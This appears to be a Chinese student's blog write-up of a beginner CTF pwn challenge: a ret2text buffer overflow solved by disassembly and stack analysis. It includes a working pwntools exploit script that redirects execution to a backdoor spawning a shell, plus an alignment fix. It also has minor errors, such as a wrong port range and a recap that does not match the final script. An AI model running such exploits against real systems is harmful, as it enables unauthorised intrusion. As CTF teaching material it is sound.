---
title: 关于我的第一道pwn题目
date : 2026-12-05 22:32:20
tags:
- 随笔
- 嘿嘿
comments: true
---

终于啊，我终于给这个私人题目看懂了，隔了整整一个月了
## 开始
关于我先拿到这个题目的时候我是很懵逼的一个状态的，对于push和pop我可以说是完全不知道是什么鬼东西，然后听到栈这个东西我可以说嘎嘣一下死了，真的一脑子空白
在听了学长非常清晰的讲解之后我依旧是半知半解好吧。。。总之现在是基本上搞明白了；

## 关于题目了解的前置
在写这个题目之前，我得先说一下很多前置内容，因为我的汇编学习实在没有精力进行一个系统的学习，所以知识点其实很散。

首先是关于栈的一个理解：
### 栈
栈（stack）是一种后进先出（LIFO，Last In First Out）的数据结构，程序运行时用它来管理函数调用、局部变量和返回地址。你可以把它想成一摞盘子：最后放上去的盘子，最先被拿走。
它可以是一种算法模式，比如c中以数组模拟栈进行存放取出排列工作，他也是实际上在cpu中进行的一个逻辑处理模式，内存和cpu之间的交流就是通过这种模式的

在汇编中，栈是内存中的一段区域，从高地址向低地址生长。有两个寄存器管着它：

- rsp（栈指针）：永远指向当前栈顶（最低的有效地址）。
- rbp（帧指针）：指向当前函数栈帧的底部，用来定位局部变量。

压栈（push）：rsp 先减 8，再把数据写到 rsp 指向的位置——所以栈向低地址长。
弹栈（pop）：先从 rsp 读出数据，再 rsp 加 8——栈顶向高地址回退。

对于这道题目，需要理解一下函数在栈帧中的运行逻辑
栈帧可以说是每个函数的“工作区”
每次调用函数，都会在栈上划出一块区域，叫栈帧，存放这个函数的：局部变量（比如在题目里开辟的输入空间 buf[32]）

函数入口用 push rbp; mov rbp, rsp; sub rsp, N 建立栈帧；出口用 leave; ret 收回。leave 等价于 mov rsp, rbp; pop rbp，把 rsp 拉回帧底、恢复调用者的 rbp；ret 从栈顶弹出返回地址送进 rip，跳回调用者。

关于栈的规则
- 栈从高地址向低地址生长。
- rsp 永远指向当前栈顶，也就是当前最低的有效地址。
- 每个槽位 8 字节（64 位下）。

对于push：
这个动作叫做压栈，压进栈的最前方
```asm
push rbp
; 等价于：
; rsp = rsp - 8      ; ① 栈顶先向低地址移 8 字节
; [rsp] = rbp        ; ② 再把 rbp 的值写到新的栈顶位置
```
先移 rsp，再写内存。 因为新数据要放到比原来栈顶更低的地址处。

对于pop：
这个动作叫做弹栈。pop 目标 也做两件事，顺序和 push 相反
```asm
pop rbp
; 等价于：
; rbp = [rsp]        ; ① 先把 rsp 指向的 8 字节读出来，送进 rbp
; rsp = rsp + 8      ; ② rsp 再向高地址移 8 字节
```
先读内存，再移 rsp。 因为要读的是当前栈顶的数据，读完才能把栈顶让出去。

push 是“栈顶先降、再写”，pop 是“先读、栈顶再升”；一个向低地址长，一个向高地址回退，数据本身不会被删。

如果要做一个比喻，栈就像一摞盘子，rsp 是你手放的位置。

- push：往最上面放一个盘子。手往上抬一格（rsp 向低地址走），新盘子放在手原来停的位置。

- pop：从最上面拿走一个盘子。手往下落一格（rsp 向高地址走），拿走的是手原来指着的最上面那个。

盘子（数据）不会因为被拿走就消失，只是不在手边了。放和拿都只在最上面操作，这就是后进先出。（顺便说一下，指针这个名字真的非常确切，就像是鼠标指针指到哪里了一样）；

这块的内容已经让我吃了很大一壶了，~~别急还有更jb绕的~~

### linux 系统指令
ok啊，也是来到了在win打开任务窗口级别难度的超难题目了啊。
由于我头一次用linux，linux我使用的是跟学长完全不一样的wsl（说实话当时学长打开终端背景好像是洛天依真的有吓我一跳），是一个非常丑的风味cmd啊，也是怀旧一波
总之这东西很轻量但是同时很冷门，虽然用起来是一样的。~~废话真多~~
首先进入一下系统，然后来进行最基本的题目准备，就是把题目拷贝进这个风味dos系统啊
进入系统，由于我这个轻量到没有图形界面，所以得敲指令来进行文件操作

先是拷贝题目啊
- ls 进行一个瞅瞅当前目录有啥的操作
- pwd —— print working directory，这还是国内吗，这哪啊这
- whoami —— 私は誰？ 
这块都是过家家啊，不细说
现在进行题目拷贝，建一个工作房间
- mkdir -p \~/challenges/first （别问为什么名字这么雷霆，问就是ai起的）
说一下这步， mkdir = make directory（建目录）。`-p` 的意思是“路径上缺的都顺手建了”。`~/challenges/first` = 家目录下的 challenges 里的 first。

- cd
进去，不说了和cmd一样的

- cp "/mnt/我的qq文件文件夹/pwn" .
拆解这条命令：`cp 源路径 目标路径`。注意源路径被双引号包住了——因为中间有 空格，不加引号 Linux 会以为你要复制两个东西。末尾的 .（一个英文句点）是“当前目录”的意思，即“复制到我这”。（WSL 的妙处：Windows 的 C 盘整个挂在 Linux 的 /mnt/c 下，可以直接访问）

然后是第一次“验货”—— file
Pwn 题给的是编译好的二进制文件，记事本打开是乱码。要看懂它得靠工具。每道题的第一条工具命令永远是 **file**：
```file pwn```
能看见
```pwn: ELF 64-bit LSB executable, x86-64, ... dynamically linked, ... not stripped```
翻译一下
| 词 | 意思 | 该关心的原因 |
|---|---|---|
| ELF | Linux 的可执行文件格式（对应 Windows 的 .exe） | 确认这是 Linux 程序 |
| 64-bit / x86-64 | 64 位程序 | 决定以后地址是 8 字节、用 `p64()` |
| dynamically linked | 运行时要借用系统里的库（libc） | 以后 ret2libc 阶段的主角 |
| **not stripped** | 没剥掉函数名 | 能直接看到每个函数叫什么、在哪 |

后面就是bonus了，执行直接cd到文件目录下./文件名就行

给它执行权限
注意 ```ls -la``` 输出开头是 ```-rw-------```，没有 ```x——x``` 就是“可执行”的标志。没权限跑，先授权：
```bash
chmod +x pwn
``` 
chmod = change mode（改权限），`+x` = 加上可执行。再看 ls -la，开头变成了 -rwx------，多了个 x。

现在正式进入题目；
## 关于ret2text
`./pwn`之后，开启了这道题的探索之旅

先看输出
程序会打印 Input:  等我输入
我瞎几把乱敲，字符就像进了黑洞，全变成滚木了

ok现在看看里面是什么好吧，**超级拆解！！**

拆解有两种方法，一个比较彻底，一个可以说比较基本，比较保守，没给他内脏扒出来

先说文静一点的

### 分析文件方法
程序是二进制，但里面藏着的文字（“字符串”）可以扫出来：
```bash
strings pwn | grep -i -E "sh|flag|cat"
```
拆解：`strings pwn` 把文件里所有可打印文字列出来；`|`（管道）把列表递给右边；`grep -i -E "sh|flag|cat" 只留下含 sh、flag、cat 的行（-i` 不分大小写，`|` 在这里是“或”）。

看看输出
```bash
miku@ROG:~/challenges/first$ strings pwn | grep -i -E "sh|flag|cat"
/bin/sh
_dl_relocate_static_pie
.shstrtab
.gnu.hash
```
看到  `/bin/sh` 了说明有shell，可以扒一手后门
file 告诉我们 "not stripped"——符号没剥。符号就是编译时保留的“名字标签”：每个函数叫什么、在代码里的地址。然后是查看它的命令：
```bash
nm pwn | sort
```
nm = names，列出所有符号；`| sort` 把结果按地址排序，方便阅读。会看到一长串，大部分是系统自带的初始化函数（如_system等），不用看懂它们，扫一遍就行。要找的是画风不同的自定义函数，能一眼看到这三个（按地址顺序）：
```bash
0000000000401196 T init       ← 初始化，无关（好像是）
00000000004011fb T backdoor   ← ？？？
0000000000401215 T vuln       ← 鬼知道这个怎念
000000000040124e T main
```
哇真是怕我做不出来，后门真的叫后门

想看看源代码，那就运行（其实也不算源代码，是cpu实际操作反汇编出来的结果）
```bash
objdump -d pwn --disassemble=backdoor
```
（需要运行库工具）

现在看见代码了，这就是backdoor具体干的事情
```bash
miku@ROG:~/challenges/first$ objdump -d pwn --disassemble=backdoor

pwn:     file format elf64-x86-64


Disassembly of section .init:

Disassembly of section .plt:

Disassembly of section .plt.sec:

Disassembly of section .text:

00000000004011fb <backdoor>:
  4011fb:       f3 0f 1e fa             endbr64
  4011ff:       55                      push   %rbp
  401200:       48 89 e5                mov    %rsp,%rbp
  401203:       48 8d 05 fa 0d 00 00    lea    0xdfa(%rip),%rax        # 402004 <_IO_stdin_used+0x4>
  40120a:       48 89 c7                mov    %rax,%rdi
  40120d:       e8 5e fe ff ff          call   401070 <system@plt>
  401212:       90                      nop
  401213:       5d                      pop    %rbp
  401214:       c3                      ret
```
仔细看看，怎么不对，%是什么鬼？
ok啊别急，看不懂的现在可以去看看我的“关于汇编学习”这篇文章，有说
> 汇编主要分为两个阅读语法，一个是**AT&T**语法，一个是?> >
> **intel**语法，两种语法的阅读顺序不一致，例如：
> ```AT&T
> mov %rdi , %rsi
> ```
> 他的意思代指rsi=rdi，而intel则相反，同样的效果写成：
> ```intel
> mov rsi , rdi
> ```
> 以下讨论的（包括我学习的）都是intel语法。

哎呀这个at&t我看不懂啊怎么办，别急啊看我替
接下来运行
```bash
objdump -d -M intel pwn --disassemble=vuln
```
让汇编从不是人类能看懂的变成不太是人类能看懂东西。-M intel 的作用就是告诉 objdump 把反汇编输出从默认的 AT&T 语法切换成 Intel 语法。这样寄存器就不用加 %，操作数顺序也更符合阅读习惯（目的操作数在前，源操作数在后）。
~~byd这雷霆汇编本来就雷霆还加个雷霆镜像谁受得了~~

ok
现在看见输出的backdoor变成了
```bash
pwn:     file format elf64-x86-64


Disassembly of section .init:

Disassembly of section .plt:

Disassembly of section .plt.sec:

Disassembly of section .text:

0000000000401215 <vuln>:
  401215:       f3 0f 1e fa             endbr64
  401219:       55                      push   rbp
  40121a:       48 89 e5                mov    rbp,rsp
  40121d:       48 83 ec 20             sub    rsp,0x20
  401221:       48 8d 05 e4 0d 00 00    lea    rax,[rip+0xde4]        # 40200c <_IO_stdin_used+0xc>
  401228:       48 89 c7                mov    rdi,rax
  40122b:       b8 00 00 00 00          mov    eax,0x0
  401230:       e8 4b fe ff ff          call   401080 <printf@plt>
  401235:       48 8d 45 e0             lea    rax,[rbp-0x20]
  401239:       ba 00 01 00 00          mov    edx,0x100
  40123e:       48 89 c6                mov    rsi,rax
  401241:       bf 00 00 00 00          mov    edi,0x0
  401246:       e8 45 fe ff ff          call   401090 <read@plt>
  40124b:       90                      nop
  40124c:       c9                      leave
  40124d:       c3                      ret

Disassembly of section .fini:
```
这斯螺母的终于改过来了好吧，后面想看其他函数可以自己拨开来看

然后讲稍微方便一点的分析文件
就是直接甩进ida，基本上啥都能看见了，按下tab键还能看见反汇编反编成c语言，真是要炸就炸的暴力点。
甚至还有注释，

back可以翻译翻译为
```C
int backdoor()
{
  return system("/bin/sh");
}
```
~~收到，暴力了啊~~ 我了

后面我就按照ida的讲了，电脑没电了暂时写到这了，周末有空补上

### 开始解题

在我们分析的时候，我们能看见文件里有三个主要的函数名，main，backdoor（看着就可疑），vuln
先看main函数
```ida
; Attributes: bp-based frame

; int __fastcall main(int argc, const char **argv, const char **envp)
public main
main proc near
; __unwind {
endbr64
push    rbp
mov     rbp, rsp
mov     eax, 0
call    init
mov     eax, 0
call    vuln
mov     eax, 0
pop     rbp
retn
; } // starts at 40124E
main endp

_text ends
```
先来完整分析一下main函数吧，这段函数很短，也确实没干多少事情
首先是前三行
开场三件套（0x40124e~0x401253）：
endbr64 是 CET 防护标记（checksec 里 IBT Enabled 的那部分，Pwn 中可无视）；
push rbp + mov rbp, rsp 是栈帧建立
mov eax, 0（出现了三次）：这是编译器的例行公事。x86-64 约定里，调用函数前 eax 需要表明“我要不要用浮点寄存器传参”（0 = 不用）。对 init、vuln 这种普通函数其实无所吊谓，但编译器统一都加上。几乎在每个 call 前都能看到它，跳过。
然后后面就是两个比较重要的call函数了，`call init（0x40125b）`调用了`init，call vuln（0x401265）`
最后一个pop rbp和retn是一个组合技，先提出之前push的老记录，然后弹回系统，相当于C里的`return 0`
为了验证一下我们分析的对不对，把他丢进ida翻译成c语言可以看见
```C
int main() {
    init();
    vuln();
    return 0;
}
```
果然是这样，那我们现在去看最大头的几个函数吧

init去看一眼，ida翻译一下
```C
int init()
{
  setvbuf(stdout, 0LL, 2, 0LL);
  setvbuf(stdin, 0LL, 2, 0LL);
  return setvbuf(stderr, 0LL, 2, 0LL);
}
```
结果发现，调 0x401196 的 init。那个函数内容是几个 setvbuf 调用——关闭输出缓冲，让 Input:  这种提示立刻显示出来，而不是攒在缓冲区里。对解题没有影响，纯粹是提升交互体验的。(ai如是说 )
那就不管了，这么多东西也不能帮助我拿到shell，跳过

好，现在转向比较重要的vuln了
vuln说
```ida
; Attributes: bp-based frame

; ssize_t vuln()
public vuln
vuln proc near

buf= byte ptr -20h

; __unwind {
endbr64
push    rbp
mov     rbp, rsp
sub     rsp, 20h
lea     rax, format     ; "Input: "
mov     rdi, rax        ; format
mov     eax, 0
call    _printf
lea     rax, [rbp+buf]
mov     edx, 100h       ; nbytes
mov     rsi, rax        ; buf
mov     edi, 0          ; fd
call    _read
nop
leave
retn
; } // starts at 401215
vuln endp
```
可以看见最重要的，如果把vuln在ida里面反编译为C语言，我们更加方便的，可以看见vuln这个函数实际上干的事情：
```Cpp
ssize_t vuln()
{
  char buf[32]; // [rsp+0h] [rbp-20h] BYREF

  printf("Input: ");
  return read(0, buf, 0x100uLL);
}
```
（*顺带说一下BYREF，BYREF 是 Ghidra 反编译器自动加的标注，意思是 by reference（按引用传递）：这个变量是把地址交给别的函数，别的函数通过这个地址直接修改它的内存。也就是说，BYREF后缀提醒我们这一块内容在后续被某个函数使用且该函数可能按地址修改这个内容*）

我们能够发现，vuln开了一个字符数组，长度为32字节，而能够发现一个比较特殊的一行代码``` return read(0, buf, 0x100uLL);```
这一行是干什么的呢？通过查阅资料，我们发现：```read(0, buf, 0x100) ```是 Linux 的系统调用函数，意思是：从某个地方读数据，读进我指定的内存，最多读这么多。三个参数依次来看
首先第一个0：是一个编号，具体指定read函数的工作模式，这是文件描述符（file descriptor），Linux 给每个打开的“数据通道”编的号。约定俗成的三个：


| 编号 | 通道 | 谁在用 |
|---|---|---|
| 0 | stdin（标准输入） | `read(0, ...)` 从输入流读入 |
| 1 | stdout（标准输出） | printf 往这里写，所以你能看到 `Input: ` |
| 2 | stderr（标准错误） | 报错信息 |


参数二：buf —— 读到哪去

这是内存地址，就是那个 32 字节的缓冲区（即刚刚开辟的32字节字符数组的名字）。read 从 0 号通道来的字节一个一个依次写进这块内存：第 1 字节写 buf[0]，第 2 字节写 buf[1]……它只管从 buf 开始写，写多少全看参数三，越界也照写（是的）。**这里就是解题关键了——读入字节的溢出**

参数三：`0x100uLL` —— 最多读多少

拆开看这个雷霆数字：
- 0x100 = 十六进制的 100 = 十进制 256
- 后缀 uLL = unsigned long long（无符号 64 位整数）的字面量标记，是 Ghidra 根据汇编里 mov edx/rdx, 0x100 的宽度推断出来的类型标注，你只要读出“256”这个数值就行
所以整行连起来：
从标准输入读数据，最多 256 字节，写到 buf 开头的内存里，然后把这行实际读到多少字节作为返回值返回。

好了，现在解题思路已经非常清晰了**既然他只开了32字节的字符数组，却读入了256字节的内容，很典型的一个越界读入，我们只需要利用越界后的内容覆盖，把call调用提前存入的返回地址给他覆盖了，替换成我们想要的地址就可以了**

现在我们逐步读一下汇编，来看我们需要覆盖第几字节到第几字节的内容吧。
先记住开场时的状态：main 执行完 `call vuln`，`call` 自动把返回地址 `0x40126a` 压进栈，所以此刻：
```Markdown
寄存器: rsp = 0x1000, rbp = 0x2000（还是 main 的地基）
栈:
0x1000 ┌──────────────────┐
       │ 0x40126a          │ ← main 压进来的返回地址 ★ 目标
       ├──────────────────┤
       │   main 的栈帧...  │
高地址 └──────────────────┘
```

现在来到第一个指令```0x401219:  push rbp```
push = ①rsp 减 8（挪出一个格子）②把 rbp 的值（main 的地基 0x2000）放进去。图形化理解就是
```Markdown
0x0FF8 ┌──────────────────┐ ← rsp
       │ 0x2000            │ ← 新写入：main 的老账本
0x1000 ├──────────────────┤
       │ 0x40126a          │ ← 返回地址，没动
       └──────────────────┘
```

然后`0x40121a:  mov rbp, rsp`把 rsp 的值 0x0FF8 抄给 rbp。rbp 从此钉死在 0x0FF8
接着指令三，可以说是圈地
运行`0x40121d:  sub rsp, 0x20`rsp 下拉 32 字节。注意 rbp 纹丝不动（mov是抄值不是绑定）。
拉出来的 0x0FD8~0x0FF7 这 32 字节就是 buf：
```Markdown
0x0FD8 ┌──────────────────┐ ← rsp（新的）
       │  buf  32字节       │ ← 空地，等 read 来写
       │  (0xFD8~0xFF7)    │
0x0FF8 ├──────────────────┤ ← rbp（锚，不动）
       │ 0x2000            │ ← 老账本（第 33~40 字节能盖到）
0x1000 ├──────────────────┤
       │ 0x40126a          │ ← 返回地址（第 41~48 字节能盖到）★
       └──────────────────┘
``` 
对着这张图数一遍距离：buf 起点 0x0FD8，返回地址 0x1000，差 0x1000 − 0x0FD8 = 0x28 = 40。距离推算完成，也就是说**我们要把输入的第41~第48字节的内容替换为跳去backdoor的地址**

现在清楚了，可以开始着手写脚来覆盖要跳去的地址了。
现在开始找跳去地址，既然我们知道了我们的目标就是跳到后门处，我们要找到backdoor的首行代码地址（这里其实是个坑，等会再说）
根据上面翻出来的backdoor的内容，我们发现backdoor头在00000000004011FB的位置，那我们现在开始写脚本

回到题目目录，我们使用nano（Linux 自带的终端编辑器，方向键移动，Ctrl+O 保存，Ctrl+X 退出）来创建一个python脚本文件
```Bash
cd ~/challenges/first
nano solve.py
```
然后我们可以发现，nano的编辑界面出现了，我们开始进行脚本编写
第一行编写导入pwn工具架构
```Python
from pwn import *
```
import 是 Python 的导入语法。* 表示导入全部——pwntools 会把一堆工具函数（p64、process、cyclic……）直接塞进你的脚本环境。写 pwn 脚本的开头固定就是这句。
第二行声明目标架构
```Python
context.arch = 'amd64'
```
这句告诉 pwntools“我打的是 64 位 x86 程序”。为什么必要：pwntools 的 p64() 要把数字打包成 8 字节（64 位）的小端序字节串，它得先知道你的目标是什么架构才不会打错包。如果不写，打包位数可能默认错误，payload 就全乱了,最常踩的坑之一。
第三行使用命令启动程序
```Python
p = process('./pwn')
```
process() 在当前目录启动 ./pwn 这个程序，返回一个"通道”对象 p。之后所有 p.sendline(...) 都会送到这个程序的 stdin（输入流），所有 p.recv() 都收它的 stdout（输出）——本质就是程序化地替我们“敲键盘、看屏幕”（以后打远程就是把这行换成 remote('IP', 端口)，其余一行不用改，这就是 pwntools 的设计精髓，真几把牛逼。）
第四、五行开始声明两个参数
```Python
OFFSET   = 40        # buf 到返回地址的距离（前面分析/实测出来的）
BACKDOOR = 0x4011fb  # backdoor 函数的入口地址（nm 查到的）
```
这段没什么好说的，就是把我们分析出来的常量命个名放在变量里，调用起来比较直观
第六行，组装payload
```Python
payload = b'A' * OFFSET + p64(BACKDOOR)
```
这是全脚本的核心，拆开看：
- b'A' * 40 → 40 个字母 A。A 只是填充物（内容无所谓），作用是把 buf 和保存的 rbp 填满，让我们的地址恰好落在返回地址的位置
- p64(0x4011fb) → 把数字翻译成 8 个字节。为什么需要翻译：网络和 stdin 传输的是字节流，不是数字。0x4011fb 按小端序打包后是字节 fb 11 40 00 00 00 00 00——CPU 从内存读地址时就是按这个顺序读的
- b'A'*40 + p64(...) → 拼接：前 40 字节填充，第 41~48 字节 = backdoor 地址，正好覆盖返回地址
接着第七行，把我们的payload发送过去
```Python
p.sendlineafter(b'Input: ', payload)
```
拆解：sendlineafter(等到的内容, 要发的内容) = “先等程序打印出 Input: ，然后把 payload 发过去并附带换行”。为什么不直接发？因为如果程序还没准备好读输入你就发，字节会堆在缓冲区里，时序乱了可能出怪事。等提示再发，比较稳。sendline 比 send 多发一个 \n——read 按行/按量读都兼容。
最后第八行，拿到shell，创建交互终端
```Python
p.interactive()
```
interactive() = “脚本发完 payload 后别退出，把终端变成我和程序之间的直通管道”。如果 exploit 成功，程序此刻已经变成一个 shell——我们的终端会出现一个 $ 提示符，我们敲的每个命令都会真的执行。
完整脚本如下
```Python
from pwn import *

context.arch = 'amd64'

p = process('./pwn')

OFFSET   = 40
BACKDOOR = 0x4011fb

payload = b'A' * OFFSET + p64(BACKDOOR)

p.sendlineafter(b'Input: ', payload)
p.interactive()
```

最后运行这个脚本
```Bash
python3 solve.py
```
弹出来了一个$，先别急着高兴好吧，`echo py`一下，看一下这个交互终端是不是真的连到shell了
可惜，没有成功，提示
```Bash
[+] Starting local process './pwn': pid 145
[] Switching to interactive mode
[] Got EOF while reading in interactive
$ echo py
[] Process './pwn' stopped with exit code -11 (SIGSEGV) (pid 145)
[] Got EOF while sending in interactive
```
读懂输出
- Switching to interactive mode → payload 已经发出去了
- Got EOF while reading → EOF = End Of File，程序的输出流关闭了——意思是程序死了，没什么可读的了。注意：shell 从来没出现过
- exit code -11 (SIGSEGV) → 程序死于 11 号信号：段错误（访问了不该访问的内存）
所以现象是：payload 发出去 → 程序立刻崩 → 没拿到 shell。我们的地址和偏移已经“生效”到某一步了（程序没有在我们发 payload 前崩溃），但在跳转链的某处摔死了。

那为什么会这样呢，这就是这一题最重要的坑，**栈对齐问题**
什么是栈对齐？x86-64 有条规定：调用任何库函数前，栈指针 rsp 必须对齐 16 字节，即执行 call 指令的那一刻，rsp 必须是 16 的倍数（≡0 mod 16）。
为什么系统这么挑剔？因为 libc 内部（包括 system）用了 movaps 这类 SIMD 指令，它们要求操作数 16 字节对齐，不达标直接段错误。而 libc 假设所有调用者都守规矩，自己不再检查。

而为什么会错位呢？我们仔细来分析
call会先压入8字节的返回地址，然后再在函数开头进行push rbp，这下rsp就对齐了，但是我们把返回地址直接替换，那backdoor这个函数实际上变成了**不是通过正常的call进入**，而是**通过ret错误的闯入了backdoor函数**，我们相当于是没开门就进入了backdoor这个房间，而内部的`call _system`看见门没开却有人进来访问，就会崩溃（其实call不会进行检查，我这个比喻有点不恰当，只是单纯没对齐，跟楼梯踩空了一样）
从 vuln 的 ret 开始算账（记住 vuln 函数体内 rsp ≡ 0，这是正常函数内部的不变量）
```x86asm
leave 执行完（pop rbp 后）:  rsp ≡ 8
ret 弹出 8 字节后:           rsp ≡ 0   ← 我们落在 backdoor 入口的瞬间
```
正常函数入口应该是 ≡8，我们却是 ≡0——天生错位。接下来 backdoor 照常执行 push rbp：
```x86asm
push rbp 后:      rsp ≡ 8
call system 前:   rsp ≡ 8   ✗ 违反 ABI！
system 内部:      movaps 碰到没对齐的地址 → SIGSEGV
```

这个情况怎么解决呢，有两种解决方式
如果这个16字节对齐问题是因为我直接跳到backdoor最开头，他又push了一次rbp导致的吧？那如果我直接越过push rbp，给返回地址接到mov rsp，rbp上行不行？
答案是肯定的，如果返回地址不填 0x4011fb，而填 0x401200：
```x86asm
我们落在 0x401200 时:   rsp ≡ 0
mov rbp, rsp:           rbp = rsp（backdoor 没有局部变量，rbp 只是个摆设，随便设）
直接 call system 前一刻: rsp ≡ 0   ✓ 合法！
```
这个情况是可以的，但不是通用的解法，是有可能隐患的
两个副作用要知道：
1. rbp 被设成了垃圾附近的位置：mov rbp, rsp 此刻 rbp 指向栈上我们 payload 上方——但 backdoor 没有局部变量，rbp 纯装饰，无影响。
2. backdoor 结尾的 pop rbp; ret 会吃进垃圾：system 返回后（比如你 shell 里敲 exit 之后）backdoor 会 pop 出垃圾、ret 到随机地址崩溃——但我们已经拿到 shell，尸体无所谓了
还有一层补充，这个跳法同时跳过了 endbr64。如果 CPU 的 IBT 防护被真正强制执行，间接跳转必须落在 endbr64 上，你的跳法会被内核拦下。但 Linux 用户态目前默认不启用 IBT 强制（checksec 显示 Enabled 只是二进制里“声明支持”），所以实践中畅通。其实只要知道有这层就行了。~~我应该没到这种程度~~

另一条路——ret 垫片（更通用的标准解法）
同样是对齐修正，更常用的是垫一条 ret 指令：
```Python
payload = b'A' * 40 + p64(0x40124d) + p64(0x4011fb)
#                        ↑ vuln 自己的 ret（或任意裸 ret，比如 0x401214）
```
vuln 的 ret 跳到 0x40124d（一条纯 ret），这条 ret 又弹 8 字节、跳向 backdoor——入口 rsp 从 ≡0 变成 ≡8，正好变成“正常入口”，backdoor 的 push rbp 全套仪式照常执行，合法。

两种方案本质相同：都是让“进入 system 的 call 前”的 rsp ≡0，一个靠少 push 一次，一个靠多 ret 一次，都是拨动 8 字节的开关。ret 垫片的优点是不依赖对函数序言的理解，任何题都能用.


现在明了了，我们来重新写脚本，按照第一种方法。
我们只需要把BACKDOOR的地址改成mov rbp, rsp位置
```Python
from pwn import *

context.arch = 'amd64'

p = process('./pwn')

OFFSET   = 40
BACKDOOR = 0x401200

payload = b'A' * OFFSET + p64(BACKDOOR)

p.sendlineafter(b'Input: ', payload)
p.interactive()
```
现在运行一下试试
```Bash
python3 solve.py
```
提示：
```Bash
miku@LAPTOP-LPULDCK6:~/challenges/first$ python3 solve.py
[+] Starting local process './pwn': pid 163
[] Switching to interactive mode
$ echo py
py
$ cat flag
cat: 'flag*': No such file or directory
$ cat flag
cat: flag: No such file or directory
$ ls
cyc.text  exp.py  pwn  solve.py
$ ./cyc.text
/bin/sh: 5: ./cyc.text: Permission denied
$ cyc.text
/bin/sh: 6: cyc.text: not found
$ ls -la
total 36
drwxr-xr-x 2 miku miku  4096 Nov  9 00:11 .
drwxr-xr-x 3 miku miku  4096 Oct 31 11:12 ..
-rw------- 1 miku miku   240 Nov  8 23:59 .gdb_history
```
太他妈好啦！做出来了，可以看见现在对我们的指令都已经有回应了，到此，这题可以算完美毕业了。。。妈的累死我了
最后看看刚刚发生了什么吧

刚才发生的事，完整复盘
1. sendlineafter 把 40个A + ret垫脚 + backdoor地址 送进了 read
2. vuln 结束，ret 弹出垫脚地址 → 跳到 0x40124d 的 ret
3. 垫脚 ret 弹出 backdoor 地址 → 相位纠正完毕，跳进 0x4011fb
4. system("/bin/sh") 执行，shell 出生，interactive() 把你的键盘接给了它
5. 你敲的 echo py 由这个 shell 执行——此刻我们的输入 = 这个进程的意志
这道题的解题思路可以总结为
```
侦察（file/checksec/strings）→ 找函数（nm）→ 读漏洞（objdump 逐行）
→ 画栈图算距离（cyclic 实测=32+8=40）→ 找后门（backdoor@0x4011fb）
→ 组装 payload（填充+gadget+地址）→ 发射（pwntools）→ 拿 shell
```
没招了

最后的最后，由于这是一道本地题，我前面也是按照本地的思路来讲的，但是因为ctf赛是线上赛，我们要链接到赛方服务器来获取flag，所以最后来讲一下怎么进行一个flag的catch操作

### 获取flag
我们打开题目路径，然后可以看见ret2text下方有一个开启实例，我们创建一个远程场景，会发现赛方给我们提供的服务器地址xx.xx.xx.xx：端口，我们记下这些。
这一串数字可以说这就像是赛方所提供的地址，我们要顺着网线（没错）到赛方给的地址去这个公寓楼的特定层数的房间里取得flag，一串代码类似是密钥一样。而我们需要这个钥匙来解开赛方给的宝箱，获取分数。

首先是xx.xx.xx.xx，跟我之前的比喻类似，他可以说是一个确切的地理位置，如黑龙江省哈尔滨市南岗区xx小区xx栋，但是他没有给出具体的门牌号，一栋楼会有很多房间，从101到2801不等，这就需要我们后面的端口了
端口一般是最高为32767的一串数字，他就像是门牌号，在同一栋居民楼下寻找到某个特定的房子才能找到特定的人。

接下来，如何连接到这个房间来取得flag呢？这时候就要用remote指令了，在我们之前的脚本里，我们只需要修改一串代码，也就是：
```Python
p = process('./pwn')
```
这一串，我们改成
```Python
p = remote('赛方给的IP地址（类xx.xx.xx.xx)',端口（如25565）)
```
为什么要这样改呢？remote和process有什么区别呢？
其实remote 和 process 都是 pwntools 提供的 Python 函数，不是 Shell 命令。两者都会返回同一个“管道对象”（通常叫 tube），所以后面的 sendlineafter、recv、interactive 用法完全一样；区别只在于程序的**另一端在哪里、通过什么方式连接**。

以下是区别

| | `process('./pwn')` | `remote('host', port)` |
|---|---|---|
| 连接对象 | 本机启动的二进制进程 | 远程服务器上的 TCP 服务 |
| 通信方式 | 本机管道（stdin/stdout） | 网络 Socket |
| 能否看到 PID、是否便于用 gdb 附加调试 | 可以 | 不行；远程程序不在本机，无法直接 gdb |
| 速度 | 本地执行，延迟极低 | 受网络延迟影响 |
| 程序环境 | 本机 WSL 的文件系统和 libc | 远程服务器的环境和 flag 文件 |
| 适合做什么 | 调试 exploit、验证偏移和 payload | 攻击真实题目环境、拿 flag |

因为 flag 文件只存在于远程服务器上。我们本地的 pwn 只是题目二进制，本地运行起来不会有 flag 文件，之前 cat flag 报 “No such file or directory” 就是这个原因。远程平台运行的是同一份二进制，但它的文件系统里放着 flag。remote('IP', 端口) 连上去之后，你的 payload 发给远程服务，最后拿到的 shell 也是远程服务器上的 shell，所以执行 cat flag 才会看到真正的答案。

至此，我们正确的解出了题目，现在真的真的真的真的算是完美做完了这道题~~我手敲的好痛啊啊啊~~